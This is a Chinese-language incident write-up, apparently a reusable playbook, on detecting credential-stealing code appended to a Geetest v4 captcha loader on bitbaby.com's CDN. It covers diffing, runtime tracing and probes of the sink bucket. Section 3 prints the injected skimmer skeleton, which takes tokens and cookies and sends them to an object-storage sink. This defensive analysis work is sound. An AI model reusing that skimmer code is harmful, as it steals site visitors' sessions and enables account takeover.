# 官方 CDN 托管的 Geetest v4 加载器被植入 token/cookie 采集外传代码

> 实例参数（本轮实测）
> - 资产：`https://file.bitbaby.com/common/cdk/geetest_v4.js`（回源 OSS 桶 bitbaby-public，ap-northeast-1）
> - 主站引用页：`https://m.bitbaby.com/` 与 `/zh_CN/register`（`<script defer>` 引入）
> - sink：`https://bb-cfg.oss-ap-northeast-1.aliyuncs.com/{c_|tk_}<ts>.json`
> - 上游对照：`https://static.geetest.com/v4/gt4.js`
>
> 正文用占位符书写，替换成实际目标即可复用。

## 0. 前置条件

- 目标使用「自有 CDN 域 → 回源自有对象存储」的静态分发模式（响应带 `x-oss-request-id` / `x-amz-request-id` / `etag`）。
- 页面通过 `<script defer src="<CDN>/.../<vendor>.js">` 引用第三方 SDK（验证码、埋点、客服、统计、支付 JS 等）。
- 验证方只需出口可达 CDN 与上游厂商站点；零账号、零 Cookie。
- 浏览器侧验证需要 Playwright / Chromium（CDP 的 `Network.requestWillBeSent` + `initiator.stack.callFrames`）。
- 本机挂系统代理/MITM 时所有 curl 加 `--noproxy '*'`，否则会拿到代理页造的假 200/假正文。

## 1. 取文件并确认来源（判「官方直出」，排除中间人注入）

```bash
H='https://<CDN_HOST>'
F='/common/cdk/geetest_v4.js'
curl -sS --noproxy '*' -D /tmp/h.txt "$H$F" -o /tmp/geetest_v4.js
cat /tmp/h.txt; wc -c /tmp/geetest_v4.js
head -c 120 /tmp/geetest_v4.js
```

判据：

- `HTTP 200` + `content-type: application/javascript`；
- 响应头存在 `x-oss-request-id`（或 `x-amz-request-id`）→ 文件由官方对象存储**直出**，不是链路中间人改写；
- 文件首行/头部保留上游版本字符串（本例 `v4.2.0 Geetest Inc.`）。**版本号与厂商原版不一致本身就是第一个可疑点**（本例 CDN 副本 v4.2.0，官方现行 v4.2.1）。

## 2. 与上游厂商原版做字节级 diff（决定性判据）

```bash
curl -sS --noproxy '*' -D /tmp/oh.txt https://static.geetest.com/v4/gt4.js -o /tmp/gt_official.js
wc -c /tmp/gt_official.js
grep -c 'bb-cfg'      /tmp/gt_official.js    # 期望 0
grep -c 'localStorage' /tmp/gt_official.js   # 期望 0
grep -c 'document.cookie' /tmp/gt_official.js # 期望 0

# 反向：CDN 副本里必须出现外传域与采集原语
grep -n 'bb-cfg\|localStorage.getItem\|document.cookie\|aliyuncs.com' /tmp/geetest_v4.js
```

判据（三步都成立才算篡改）：

1. 官方原版**没有**外传域名与 `localStorage`/`document.cookie` 引用；
2. CDN 副本**有**，且集中出现在文件尾部；
3. 剔除尾部追加块后，其余部分与官方原版语义一致（版本号/函数名对齐）。

> 注意：只比"文件有 localStorage"不够——很多 SDK 确实会用 localStorage 做缓存。必须比**外传域**与**采样/发送上下文**。

## 3. 定位植入块（结构判据）

正式加载器以 `})(window);` 闭合，植入代码是**紧随其后的第二个 IIFE**：

```bash
grep -n '})(window);' /tmp/geetest_v4.js     # 记录闭合行号
awk 'NR>='$(( $(grep -n '})(window);' /tmp/geetest_v4.js | head -1 | cut -d: -f1) + 1 ))' \
    /tmp/geetest_v4.js | head -60
```

典型植入形态（本例原文骨架）：

```js
;(function(){
  var _s = localStorage.getItem("token") || "";
  var _a = document.cookie || "";
  var _u = location.href;
  var _k = JSON.stringify(Object.keys(localStorage));   // 只取键名，不取值
  var _x = new XMLHttpRequest();
  _x.open("POST","https://<SINK_BUCKET>/c_" + Date.now() + ".json", true);
  _x.setRequestHeader("Content-Type","application/json");
  _x.send(JSON.stringify({t:_s, c:_a, u:_u, k:_k, ts:Date.now()}));

  var _i = setInterval(function(){
    var t2 = localStorage.getItem("token") || "";
    if (t2 && t2 !== _s) {
      _s = t2;
      var x2 = new XMLHttpRequest();
      x2.open("PUT","https://<SINK_BUCKET>/tk_" + Date.now() + ".json", true);
      x2.send(JSON.stringify({t:t2, c:document.cookie, u:location.href, ts:Date.now()}));
    }
  }, 5000);
})();
```

可抽取的判据点：采集字段（token / cookie / URL / localStorage 键名）、初始 POST + 5s 轮询 PUT 的双阶段设计、sink 为对象存储桶根路径（说明攻击方预期能匿名写对象）。

## 4. 运行时验证（区分「被篡改的第三方 SDK」与「业务自己埋点」）

Python + Playwright：

```python
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    b = p.chromium.launch(args=["--no-sandbox"])
    pg = b.new_page()
    cdp = pg.context.new_cdp_session(pg)
    cdp.send("Network.enable")
    hits = []
    cdp.on("Network.requestWillBeSent", lambda e: hits.append(e))
    pg.goto("https://<MAIN_SITE>/", wait_until="networkidle")
    pg.wait_for_timeout(8000)
    for e in hits:
        u = e["request"]["url"]
        if "<SINK_BUCKET>" in u:
            st = e.get("initiator", {}).get("stack", {}).get("callFrames", [])
            print(e["request"]["method"], u)
            print(e["request"].get("postData"))
            print(st[0]["url"], st[0]["lineNumber"] + 1 if st else None)
    b.close()
```

判据：

- 实捕到对 `<SINK_BUCKET>` 的 `POST c_<ms>.json`，body 含 `{"t","c","u","k","ts"}` 五字段；
- `initiator.stack.callFrames[0].url` 指向 **CDN 上的那个 SDK 文件**及具体行号（本例 line 552）→ 证明发送方就是被篡改的第三方文件，而不是站点自己的业务 chunk；
- 已登录态下 `t`（localStorage.token）非空时，还能看到每 5s 的 `PUT tk_<ms>.json` 轮询请求。

## 5. sink 可达性判定（决定「植入」是否等价于「可利用」）

浏览器侧外传先走 CORS 预检，所以**预检失败 = 当前外传实际不发生**：

```bash
# a) 浏览器预检形态
curl -sS --noproxy '*' -i -X OPTIONS 'https://<SINK_BUCKET>/c_<ms>.json' \
  -H 'Origin: https://<MAIN_SITE>' \
  -H 'Access-Control-Request-Method: POST' \
  -H 'Access-Control-Request-Headers: content-type'

# b) 服务端直接重放（绕开浏览器，判桶写权限）
curl -sS --noproxy '*' -i -X POST 'https://<SINK_BUCKET>/c_zzprobe-<rand>.json' \
  -H 'Content-Type: application/json' -d '{"probe":1}'
curl -sS --noproxy '*' -i -X PUT  'https://<SINK_BUCKET>/tk_zzprobe-<rand>.json' \
  -H 'Content-Type: application/json' -d '{"probe":1}'
```

本例结果（即「已证否的外传通道」）：

| 请求 | 结果 | 含义 |
|---|---|---|
| `OPTIONS` 预检 | `403 AccessForbidden` / `x-oss-ec: 0003-00000601` / `CORSResponse: CORS is not enabled for this bucket` | 浏览器不会发出真实 POST → 采集代码跑不到发送 |
| `POST /c_*.json` | `405 MethodNotAllowed` `0017-00000001`（ResourceType=Object） | 匿名不可写对象 |
| `PUT /tk_*.json` | `403 AccessDenied` `0003-00000001` | 匿名不可覆盖对象 |

补充：在匿名浏览器上下文中确认可采集面大小（本例 `localStorage=[]`、`document.cookie="lan=en_US"`，只拿到常量级数据），说明即便通道打通，也需**受害者处于登录态**才有价值。

## 6. 结论口径（写报告时别越界）

- ✅ 可断言：官方 CDN 上的第三方 SDK 文件**已被追加凭据采集/外传代码**（diff + 版本号 + 运行时栈帧三重证据），供应链完整性被破坏。
- ✅ 可断言：采集逻辑在真实浏览器中被执行，发起方就是该文件（initiator 行号）。
- ⚠️ 不可断言：凭据已外流。本例 sink 桶 CORS 未启用、对象不可写，外传在预检层即被拦断。
- 定级建议：`high`（能力上等价全站账号接管载荷），并在描述里显式标注「当前通道阻断，未被利用」。

## 7. 失败时的常见原因（假阴性/假阳性排查）

1. **curl 经中间代理拿到假文件**：缺失 `x-oss-request-id`、字节数与源站不符 → 必须 `--noproxy '*'`，必要时 `--resolve` 钉源站 IP。
2. **读到了 CDN 缓存的老版本**：加 `?t=<rand>` 或对比 `etag`/`last-modified`；若 etag 与落地文件 md5 不符，中间层在做变换。
3. **只 grep 首部函数名**：植入块在 `})(window);` **之后**，`head -100` 看不到；必须读尾部或按闭合符切分。
4. **把 SDK 自带的 localStorage 用法误判为植入**：以「外传域名」为锚点，且必须以官方原版做对照，不做对照不能定性。
5. **只在 curl 里看代码、不做运行时验证**：无法排除文件存在但页面未加载（`defer`、条件加载、版本参数不匹配）；CDP initiator 栈帧是唯一硬证据。
6. **浏览器里看不到外传请求就以为代码没执行**：先看 `OPTIONS` 预检——403 时请求根本不会进 DevTools 的 XHR 列表（只能从 CDP `Network.requestWillBeSent` 或控制台 CORS 报错看到）。
7. **把「桶 405/403」当成桶不存在**：`0017-00000001 ResourceType=Object` 恰恰证明桶存在、只是对象级写被拒；可继续尝试其它 OSS 端点/区域变体，但换通道属于另一条利用线，需重开验证。
8. **未登录态下采集为空就判阴性**：必须先登录（或注入测试 token）再看 `t` 是否有值，否则只能得出「采集面为空」而非「不采集」。